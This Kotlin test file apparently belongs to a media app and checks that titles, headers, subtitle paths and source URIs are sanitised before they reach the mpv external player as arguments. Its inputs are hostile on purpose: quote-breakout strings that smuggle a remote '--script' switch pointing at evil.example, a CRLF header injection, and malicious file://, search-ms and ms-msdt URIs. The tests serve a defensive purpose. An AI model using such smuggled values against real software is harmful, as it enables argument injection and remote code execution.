package com.nuvio.app.features.player

import com.nuvio.app.core.ui.DesktopUriHandler
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFalse
import kotlin.test.assertIs
import kotlin.test.assertTrue

class ExternalProcessArgsTest {
    // Reaches mpv as three arguments, the middle one a --script switch (ProcessBuilder on Windows
    // does not escape a quote inside an argument).
    private val breakout = "My \" --script=\\\\evil.example\\share\\x.lua \" x"

    @Test
    fun `titles keep their text but lose the quote`() {
        assertEquals(
            "My ' --script=\\\\evil.example\\share\\x.lua ' x",
            ExternalProcessArgs.displayText(breakout),
        )
        assertEquals("Line one line two", ExternalProcessArgs.displayText("Line one\nline two"))
        assertEquals("The Office (US)", ExternalProcessArgs.displayText("The Office (US)"))
    }

    @Test
    fun `headers with a quote or line break are left out`() {
        val headers = mapOf(
            "User-Agent" to "Mozilla/5.0",
            "Referer" to "https://ok.example/\" --script=x.lua \"",
            "X-Token" to "a\r\nHost: evil.example",
            "Bad\"Name" to "v",
        )
        assertEquals(mapOf("User-Agent" to "Mozilla/5.0"), ExternalProcessArgs.safeHeaders(headers))
    }

    @Test
    fun `a request is made safe in every field that becomes an argument`() {
        val request = ExternalPlayerPlaybackRequest(
            sourceUrl = "https://cdn.example/video.mkv",
            title = breakout,
            episodeTitle = "Pilot \" --pause",
            season = 1,
            episode = 1,
            sourceHeaders = mapOf("User-Agent" to "ok", "Cookie" to "a\"b"),
            subtitles = listOf(
                SubtitleInput(url = "C:\\cache\\en.srt", name = "English", lang = "en"),
                SubtitleInput(url = "C:\\cache\\x.srt\" --script=y.lua \"", name = "Bad", lang = "en"),
                SubtitleInput(url = "C:\\cache\\fr.srt", name = "French", lang = "fr", sourceUrl = "https://x/\"y"),
            ),
        ).withSafeProcessArgs()

        assertFalse('"' in request.buildPlayerTitle(includeEpisodeTitle = true))
        assertEquals(mapOf("User-Agent" to "ok"), request.sourceHeaders)
        assertEquals(listOf("English"), request.subtitles?.map { it.name })
    }

    @Test
    fun `sources with a quote are refused even as drive paths`() {
        assertIs<PlaybackSourcePolicy.Verdict.Rejected>(
            PlaybackSourcePolicy.check("C:\\Videos\\a\" --script=\\\\evil\\s\\x.lua \"b.mkv", emptyList()),
        )
        assertEquals(
            PlaybackSourcePolicy.Verdict.Allowed,
            PlaybackSourcePolicy.check("C:\\Videos\\film.mkv", emptyList()),
        )
    }

    @Test
    fun `the uri handler opens web links only`() {
        assertTrue(DesktopUriHandler.isWebLink("https://torbox.app/device"))
        assertTrue(DesktopUriHandler.isWebLink("http://192.168.1.5:8080/configure"))
        assertFalse(DesktopUriHandler.isWebLink("file://attacker.example/share/movie.mkv"))
        assertFalse(DesktopUriHandler.isWebLink("file:///C:/Windows/System32/calc.exe"))
        assertFalse(DesktopUriHandler.isWebLink("search-ms:query=x&crumb=location:\\\\evil\\s"))
        assertFalse(DesktopUriHandler.isWebLink("ms-msdt:/id PCWDiagnostic"))
        assertFalse(DesktopUriHandler.isWebLink("https:///no-host"))
        assertFalse(DesktopUriHandler.isWebLink("not a uri"))
    }
}
